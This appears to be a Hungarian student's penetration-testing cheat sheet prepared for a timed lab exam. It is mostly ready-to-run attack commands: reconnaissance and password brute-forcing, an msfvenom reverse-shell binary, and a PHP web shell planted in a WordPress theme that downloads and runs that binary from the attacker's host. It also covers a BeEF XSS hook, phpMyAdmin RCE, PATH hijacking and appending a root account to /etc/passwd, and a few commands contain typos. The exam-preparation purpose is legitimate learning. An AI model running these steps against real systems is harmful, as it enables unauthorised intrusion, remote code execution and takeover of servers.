utolsó frissítés dátuma: 2026.11.03 16:00

Linkek:
- **Reverse Shell Generator (A legpraktikusabb eszköz):** [revshells.com](https://www.google.com/goto?url=CAESVwHrOzAVoYHVVw6ZI3yKAfUk_jnUXLeT4rU0qOgumsBic6R3AzRSIWLMkiepmXwWbnIhd1uXIj47lF23XlJnv7mSpIaHr9u_NSDGpvvwVTrVTbt87qCXwg) - Interaktív felület, ahol csak beírod az IP-det és a portodat, és azonnal legenerálja neked az összes létező nyelven (Bash, Python, PHP, Netcat, Ncatt, Msfvenom) a kész parancsokat.
- **Reverse shell gyűjtemény:** Internal All The Things - [Reverse Shell Cheat Sheet]([https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/)) - Kiváló gyűjtemény a TTY shell stabilizálási trükkökkel együtt.
- **Payload All The Things:** [GitHub - PayloadAllTheThings](https://www.google.com/goto?url=CAEScAHrOzAVJljJoZewvMC3YHCDm2-3QZMJ7vQQz-gCn5nJWMp92u2wOgIniLmGfl_D_AG-8hS5lj6QDif6tt07ugW3CtVFr5dtTMM6-fcfwIUImQg3NW8MUPKCASvCR_ZDr1mV8UNkbruml2JPoGMg4go) - A kiberbiztonsági szakma egyik legnagyobb "szentírása". Külön web shell, fordított shell és fájlfeltöltési (File Upload) megkerülési technikákkal.
- **Nmap Hivatalos Csalólap:** [Nmap Reference Guide](https://www.google.com/goto?url=CAESWwHrOzAVmosdFHlmcQyw5Lv3si5nlTFCWUeVHBw_uIhD99w3XSSTwmxdpIWHEOPQeKeyO_lSU1_mbjp26cTx9GYMIQZlg7tbLA1MTvQG316SO0ZqvpwJqNu52Ho) - Minden létező scan típus és időzítési flag pontos leírása.

---
# Nmap (Alapok és Ping letiltása)

Ha a célpont tűzfala blokkolja az ICMP (ping) kéréseket, az Nmap alapértelmezetten "halottnak" láthatja a gazdagépet. Ezt a `-Pn` kapcsolóval lehet megkerülni (kihagyja a host discovery fázist).

```shell
OWN=
TARGET=

# Alapvető portpásztázás a megadott tartományon, ping nélkül
sudo nmap -Pn -p <RANGE> $TARGET

# Ping letiltása és gyors szkennelés
nmap -Pn $TARGET

# Saját gépen futó listenerek ellenőrzése (nyitott TCP portok és a hozzájuk tartozó folyamatok)
ss -tlpn
```

---

# Éles hackelés no. I (Felderítés és Brute-Force)

1. Nmap (Részletes felderítés)

```shell
# SYN stealth scan, verziódetekció a megadott portokon 
sudo nmap -sS -sV -p <RANGE> <TARGET_IP>
```

2. Könyvtár- és fájlkeresés (Dirb / Dirbuster / Gobuster)

```shell
# Alapértelmezett keresés a közös szójegyzékkel
dirb http://<TARGET_IP> /usr/share/wordlists/dirb/common.txt

# Kifejezetten az /admin/ alkönyvtár pásztázása
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt
```

3. Hydra (Hitelesítési adatok tesztelése HTTP-n keresztül)

```shell
# Példa HTTP Basic Authentication törésére az /admin könyvtárban:
hydra -l admin -P /usr/share/wordlists/rockyou.txt <TARGET_IP> http-get /admin/
```

4. Dirb (Hitelesített / Rekurzív keresés kiterjesztésekkel)

```shell
# Keresés egy adott könyvtárban
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt

# Hitelesített keresés (-u felhasználó:jelszó), PHP kiterjesztésre szűrve (-X), rekurzívan (-r)
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt -u admin:password123 -X .php -r
```

---

# Éles hackelés no. II (Reverse Shell és Kódvégrehajtás)

1. Msfvenom payload generálása

```shell
# Linux x64 Reverse TCP ELF bináris gyártása
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<OWN_IP> LPORT=4444 -f elf > revshell.elf

# Elérhető payloadok listázása (Ellenőrzés)
msfvenom -l payloads
```

2. Helyi webszerver indítása a fájl kiszolgálásához

```shell
# Ahol a generált revshell.elf található, ott indítsd el
python3 -m http.server 8000
```

3. TERMINAL II. - Netcat listener indítása

```shell
# Kapcsolat fogadása a 4444-es porton (Javasolt a -n és -e/v helyett a -lvnp használata)
nc -lvp 4444
```

4. PHP web shell / végrehajtó script írása !!!

_(Javítás: Fontos, hogy a python szervered a **8000-es porton fut**, így a PHP scriptben a `wget` parancsnál kötelező kitenni a portot, különben a célszerver a 80-as alapértelmezett porton keresné a fájlt! Továbbá érdemes a hátterezést `&` jelet kitenni a végére, nehogy a weboldal betöltése lefagyjon.)_

**Lépések**

```shell
cd /tmp
rm -f /tmp/<SHELL_NAME>
wget http://<OWN_IP>/<SHELL_NAME>
chmod 777 /tmp/<SHELL_NAME>
/tmp/<SHELL_NAME>
```

```php
<?php
// Letöltés a 8000-es portról, jogosultságadás, majd futtatás a háttérben
exec('cd /tmp; rm -f revshell.elf; wget http://<OWN_IP>:8000/revshell.elf; chmod +x revshell.elf; ./revshell.elf &', $output, $result_code);

echo "Returned with status $result_code and output:\n";
print_r($output);
?>
```

5. Végrehajtás

Töltsd fel a PHP fájlt a sebezhető felületre (vagy írd felül egy meglévő sablon fájlját), majd hívd meg a böngészőből (pl. `http://<TARGET_IP>/wp-content/themes/twentytwenty/comments.php`).

6. TERMINAL II. - TTY Shell stabilizálása

Amikor a Netcat elkapja a kapcsolatot, a shell korlátozott lesz. Stabilizáljuk Python segítségével:

```shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

7. TERMINAL I. - Metasploit payloadok keresése

```shell
# Lépj be a konzolba 
msfconsole 
# A konzolon belül listázd a payloadokat vagy keress rájuk 
msf6 > show payloads 
msf6 > search type:payload platform:linux
```

---

# Wordpress hackelés

## I. Megközelítés: Manuális és WPScan alapú tesztelés

0. Felderítés és Portpásztázás

A célpont elérhetőségének ellenőrzése és a nyitott portok, futó szolgáltatások verzióinak felderítése.

```shell
# Elérhetőség ellenőrzése
ping -c 4 <TARGET_IP>

# TCP SYN és Verzió detekciós pásztázás (Root/Sudo jog szükséges a SYN-hez)
nmap -sS -sV <TARGET_IP>
```

1. WordPress specifikus sebezhetőség- és felhasználó-felderítés

A `wpscan` segítségével azonosíthatók a sebezhető bővítmények (`ap`), témák (`at`) és a regisztrált felhasználók (`u`).

```shell
sudo wpscan --url http://<TARGET_IP> -e at,ap,u
```

_Sikeres lefutás esetén a kimenet megmutatja a létező felhasználóneveket (pl. `admin`)._

2. Jelszó-brute-force támadás (Szótár alapú)

Ha megvan a felhasználónév, a `rockyou.txt` szójegyzék segítségével megkísérelhető a jelszó kitalálása.  
_(Javítás: a gyári Kali Linux útvonal `/usr/share/...` és nem `/user/share/...`)_

```shell
sudo wpscan --url http://<TARGET_IP> -U admin -P /user/share/wordlists/rockyou.txt
```

3. Adminisztrációs felület és Perzisztencia (Web Shell)

Sikeres bejelentkezés után a `http://<TARGET_IP>/wp-admin` felületen a sablonszerkesztő segítségével egy meglévő PHP fájl (pl. `comments.php`) módosításával kód-végrehajtás érhető el.

4. Kártevő (Payload) generálás és Reverse Shell indítás

I. **Payload elkészítése:** Generáljunk egy Linux x64-es reverse shell binárist `msfvenom`-mal. _(Javítás: A kimeneti fájl neve egyezzen meg a PHP-ban hivatkozott névvel!)_

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<OWN_IP> LPORT=4444 -f elf > revshell.elf
```

 II. **Kiszolgáló indítása:** Indítsunk egy ideiglenes HTTP szervert a saját gépünkön azon a porton, ahonnan a célszámítógép le fogja tölteni a binárist. _(A PHP kód alapértelmezett HTTP portot (80) feltételez, így vagy a python szervert kell 80-as porton indítani sudo-val, vagy a PHP-ban átírni a portot 8000-re!)_

```shell
# Ha a PHP-ban http://<SAJÁT_IP>:8000/revshell.elf szerepel: 
python3 -m http.server 8000
```

III. **Netcat figyelő (Listener) indítása:** Egy másik terminálban indítsunk egy figyelőt a reverse shell fogadására:

```shell
nc -lvnp 4444
```

IV. **PHP kód beillesztése és végrehajtása:** Illesszük be a módosított kódot a WordPress 
`comments.php`-ba, majd látogassunk el az oldalra, ami meghívja ezt a PHP fájlt.

```shell
<?php
// Letölti, futtathatóvá teszi és háttérben elindítja a reverse shellt
exec('cd /tmp && rm -f revshell.elf && wget http://<SAJÁT_IP>:8000/revshell.elf && chmod +777 revshell.elf && ./revshell.elf &');
?>
```

V. 5. **TTY Shell stabilizálás:** Amint a Netcat kapcsolat létrejött, a korlátozott shellből egy teljes értékű Bash shellt nyithatunk:

```shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## II. Megközelítés: Metasploit Framework (msfconsole)

A manuális módszer helyett a Metasploit beépített moduljaival automatizálható a folyamat, ha ismert sebezhetőség vagy érvényes hitelesítési adat áll rendelkezésre.

```Shell
# Msfconsole indítása
msfconsole 
```

Keresés és modul kiválasztása

```shell
msf6 > search wordpress shell
```

Ez kilistázza a különböző WordPress exploitokat (pl. `exploit/unix/webapp/wp_admin_shell_upload`, ami érvényes admin jelszó birtokában automatikusan feltölt egy backdoor-t).

```shell
msf6 > use exploit/unix/webapp/wp_admin_shell_upload
```

Opciók beállítása és ellenőrzése

```shell
msf6 exploit(...) > show options
msf6 exploit(...) > set RHOSTS <TARGET_IP>
msf6 exploit(...) > set USERNAME admin
msf6 exploit(...) > set PASSWORD <KITALÁLT_JELSZÓ>
msf6 exploit(...) > set LHOST <OWN_IP>
```

Payloadok listázása és végrehajtás

A `show payloads` paranccsal megnézhetjük az adott modulhoz használható payloadokat (pl. generic reverse shell vagy Meterpreter).

```shell
msf6 exploit(...) > show payloads
msf6 exploit(...) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf6 exploit(...) > exploit
```

Sikeres futás esetén egy interaktív **Meterpreter** sessiont kapunk, ami sokkal több beépített funkcióval rendelkezik, mint egy sima Netcat (`nc`) kapcsolat.

---

# WordPress ThecartPress Exploit

## 1. Felderítés

- Cél weboldal CMS-ének azonosítása (pl. `wpscan` vagy manuális nézegetés: `/wp-content/plugins/`)
- Plugin verzió megállapítása (ThecartPress plugin)

## 2. Exploit keresése

- **exploit-db.com** – keresés: "ThecartPress"
- A talált exploit általában SQL injection vagy file upload / RCE típusú sebezhetőséget ír le a plugin egy konkrét verziójára

## 3. Exploit leírásának elolvasása

- Exploit-db oldalon mindig ott a **pontos használati útmutató** (paraméterek, endpoint, payload formátuma) — ezt kell követni lépésről lépésre, mert verziónként eltérhet a pontos útvonal/paraméter

## 4. Futtatás (általános minta)

```bash
python3 <FILE>.py $TARGET <PARAMETERS>
```

- Ha SQLi típusú: gyakran adatbázis-tartalom (pl. admin hash) kinyerésére használható
- Ha file upload/RCE típusú: webshell feltöltésére, majd parancsvégrehajtásra ad lehetőséget

## 5. Következő lépés

Sikeres kihasználás után ugyanaz a logika, mint a phpMyAdmin esetnél:

- interaktív shell felupgrade-elése (`pty.spawn`)
- LinPEAS futtatása privilege escalationhoz

---

# BeEF Framework (Browser Exploitation Framework)

## 1. Mi ez?

A BeEF egy **kliens oldali (JavaScript alapú)** exploitation keretrendszer — nem a szervert, hanem az **áldozat böngészőjét** célozza meg egy "hook" JS scripten keresztül.

## 2. Indítás

```bash
sudo beef-xss
```

- Ez elindítja a BeEF szervert, és ad egy admin felület URL-t (pl. `http://127.0.0.1:3000/ui/panel`) + egy hook script URL-t (`http://<OWN_IP>:3000/hook.js`)

## 3. Hook befecskendezése (horogbaejtés)

A hook.js-t be kell juttatni az áldozat által megnyitott oldalba, pl.:

```html
<script src="http://<OWN_IP>:3000/hook.js"></script>
```

Tipikus forgatókönyvek (oktatási/teszt környezetben):

- Stored XSS sebezhető felületbe beszúrva (pl. egy sebezhető kommentmezőbe)
- Saját, kontrollált teszt HTML oldalba ágyazva

## 4. Admin panel használata

Miután az áldozat böngészője betölti a hook-ot, megjelenik a BeEF admin felületen "online browser"-ként:

- **Commands** fül → előre elkészített modulok (pl. social engineering, browser info gyűjtés, redirect, stb.)
- Böngésző típusa/verziója alapján a BeEF megmutatja, mely modulok "működőképesek" (zöld ikon)

---

# PHPMyAdmin feltörés – lépések összefoglalva

## 1. Célpont beállítása

```bash
TARGET=<TARGET_IP>
```

## 2. Exploit keresése és letöltése

- PhpMyAdmin verzió meghatározása (pl. 4.8.1 – ismert sebezhetőség)
- Exploit keresése az **exploit-db.com**-on a verzióhoz illeszkedő PHP exec/RCE exploitra
- Exploit letöltése (pl. `pma.py`)
- Az exploit leírásának (description) elolvasása, hogy lássuk a pontos paraméterezést

## 3. Exploit futtatása

```bash
python3 pma.py <OWN_IP> 80 /phpmyadmin pma pmapass "ip a; uname -a"
```

- A `""` közötti rész a távoli gépen lefuttatandó parancs (itt: hálózati config + rendszerinfó lekérése)
- Ez egy PHP kód-végrehajtási (RCE) sebezhetőséget használ ki a phpMyAdmin hitelesített felületén keresztül
- Ezek után az `msfvenom`, `python3` és `nc` kódokat mindenképpen le kell futtatni

## 4. Terminál "felupgrade"-elése (interaktív shell)

A webshell/RCE sokszor nem interaktív — ezért:

```bash
python3 -c "import pty; pty.spawn('/bin/bash')"
```

Ez egy valódi, interaktívabb bash shellt ad.

## 5. Privilege Escalation (PE) előkészítése

- `msfvenom` segítségével payload generálása egy **másik terminálban** (pl. reverse shell vagy egyéb payload)
- **LinPEAS** letöltése a célgépen jogosultság-kiterjesztési lehetőségek feltérképezéséhez:

```bash
wget http://<OWN_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

(A saját gépeden közben egy egyszerű HTTP szervert kell futtatni, pl. `python3 -m http.server 8000`)

## 6. Jogosultsági hibák vizsgálata

- **ACL (Access Control List)** ellenőrzése:

```bash
ls -l /etc/passwd
getfacl /etc/passwd
```

- A hozzáférést user/group ID alapján bírálja el a rendszer
- **SUID / SGID / Sticky bit** keresése:

```bash
ls -l
find / -perm -4000 -type f 2>/dev/null   # SUID
find / -perm -2000 -type f 2>/dev/null   # SGID
```

---

# John the Ripper – jelszó feltörés

## 1. Hash formátum

Linux `/etc/shadow`-stílusú sor (7 mező, kettősponttal elválasztva):

```
user:<PASSWORD_HASH>:::::
```

A hash-t egy fájlba kell menteni (pl. `bobpassword.txt`).

## 2. Törés rockyou wordlistával

```bash
sudo john bobpassword.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=crypt
```

- A `$y$` prefixű hash **yescrypt** típusú jelszóhash-re utal, ezért kell a `--format=crypt`

## 3. Eredmény megtekintése

```bash
john --show bobpassword.txt
```

## 4. John → Hashcat átmenet

Ha a John lassú vagy nem támogatja a formátumot, a hash átvihető **Hashcat**-be (GPU-gyorsítás miatt gyorsabb lehet), a megfelelő mode (`-m`) kiválasztásával a hash típusának megfelelően.

---

[gtfobins.github.com](https://gtfobins.org/)
library hijacking
path hijacking

---

- ip - sérülékenység - route-válni (jogosultságok kell kapni)
- flag-ek helye meg lesz adva pl.: /home/valami
- 100 perces zh
- Egy cél gép abban max 5 flag min 4

phpmyadmin SUIDbit keresése
**gtfobins.org keresés**
/etc/group
/etc/shadow
/etc/passwd + jog
getfacl /etc/passwd
cat /etc/passwd
jelszó hash - john the ripper
bob:HASH::::: -> bobpassw
sudo john bobpassw --worldlist=/usr/share/wordlists/rockyou.txt --format=crypt
su bob -> kapott jelszó
sudo -l
- szélességi keresés, vagy sudo 
cd /home/bob
find / -perm -u=s 2>/dev/null
cat pw*
echo 'import pty;print("shell indul");pty.spawn("/bin/bash")' > random.py
sudo -u juliet /usr/bin/python3 /home/bob/file.py
sudo -l
find / -perm -u=s 2>/dev/null
cd /home/juliet
cat message_file
program kimenete vizsgálat (pl. df-lesz a kimenet, struktúra)
echo "bash" > df
ls -l
chmod 777 df
./message_file
export PATH=/home/juliet:<OLD_PATH>
./message_file
cat /etc/passwd -> josh
- josh jelszava átírás
hacker:x:0:0::/home/josh:/bin/bash
openssl passwd -5 a -> 

FONTOS KÓD!!!
```shell
echo 'hacker:$5$qvyo6OuqKbaI.O.Q$5qCbi1SLdcn8fmu1f9MhdLT.u52eOvFvR5TpTZqc8n3:0:0::/home/josh:/bin/bash' >> /etc/passwd
```

su hacker

root@reverse - max pont ötös :-)

phpmyadmin jelszó és felhasználó
!!! burpsuite 
request send to intruder

foxy proxy options 

védekezésnek egyforma status code és egyforma length
illetve a random string hosszak webfejlesztésnek



---
# 0. Saját és Target beállítása

```bash
OWN=
TARGET=
```

# 1. Felderítés és Hálózati Scanek

**Nmap (Alap és Ping letiltása `-Pn`):**

```bash
ping -c 4 <TARGET_IP>
sudo nmap -Pn -p- <TARGET_IP>
sudo nmap -sS -sV -p <RANGE> <TARGET_IP>
```

**Helyi portok ellenőrzése:**

```bash
ss -tlpn
```

**Webes könyvtárkeresés (Dirb):**

```bash
dirb http://<TARGET_IP>/ /usr/share/wordlists/dirb/common.txt
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt -u admin:password123 -X .php -r
```

**WordPress Enumeráció (WPScan):**

```bash
sudo wpscan --url http://<TARGET_IP> -e at,ap,u
sudo wpscan --url http://<TARGET_IP> -U admin -P /usr/share/wordlists/rockyou.txt
```

# 2. Reverse Shell & Kódvégrehajtás

**1. Payload generálás (Saját gépen):**

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<OWN_IP> LPORT=4444 -f elf > revshell.elf
```

**2. HTTP szerver indítása a fájl kiszolgálásához (Saját gépen):**

```bash
python3 -m http.server 8000
```

**3. Netcat Listener indítása (Második terminálban):**

```bash
nc -lvnp 4444
```

**4. Letöltés és futtatás a célszerveren (PHP Web Shell vagy RCE révén):**

```bash
cd /tmp
rm -f revshell.elf
wget http://<OWN_IP>:8000/revshell.elf
chmod +777 revshell.elf
./revshell.elf &
```

_(PHP verzió beillesztéshez)_:

```php
<?php
exec('cd /tmp && rm -f revshell.elf && wget http://<OWN_IP>:8000/revshell.elf && chmod +777 revshell.elf && ./revshell.elf &');
?>
```

**5. TTY Shell Stabilizálása (Ha megvan a Netcat kapcsolat):**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

# 3. Jogosultság-kiterjesztés (Privilege Escalation)

**Alapvető ellenőrzések:**

```bash
sudo -l
find / -perm -u=s 2>/dev/null
ls -l /etc/passwd
getfacl /etc/passwd
```

**LinPEAS futtatása a gyors felderítéshez:**

```bash
wget http://<OWN_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

**Jelszófeltörés John the Ripperrel (pl. /etc/shadow hash):**

```bash
# 1. Mentsd a hash-t egy fájlba (pl. bobpassw)
sudo john bobpassw --worldlist=/usr/share/wordlists/rockyou.txt --format=crypt
su bob
```

**Python SUID / Wrapper futtatás:**

```bash
echo 'import pty;print("shell indul");pty.spawn("/bin/bash")' > random.py
sudo -u juliet /usr/bin/python3 /home/bob/file.py
```

# 4. Speciális Technikák

### PATH Hijacking

Ha egy emelt jogú szkript (pl. `./message_file`) hiányos útvonallal hív meg egy parancsot (pl. `df`):

```bash
echo "bash" > df
chmod 777 df
export PATH=$PWD:$PATH
./message_file
```

### `/etc/passwd` Modifikáció (Root jog)

Ha írhatod az `/etc/passwd` fájlt, hozz létre egy `hacker` nevű root (`0:0`) felhasználót:

```bash
# 1. Jelszó hash generálás (az 'a' jelszóhoz)
openssl passwd -5 a

# 2. Beszúrás az /etc/passwd végére
echo 'hacker:$5$qvyo6OuqKbaI.O.Q$5qCbi1SLdcn8fmu1f9MhdLT.u52eOvFvR5TpTZqc8n3:0:0::/home/josh:/bin/bash' >> /etc/passwd

# 3. Belépés root-ként
su hacker
```

---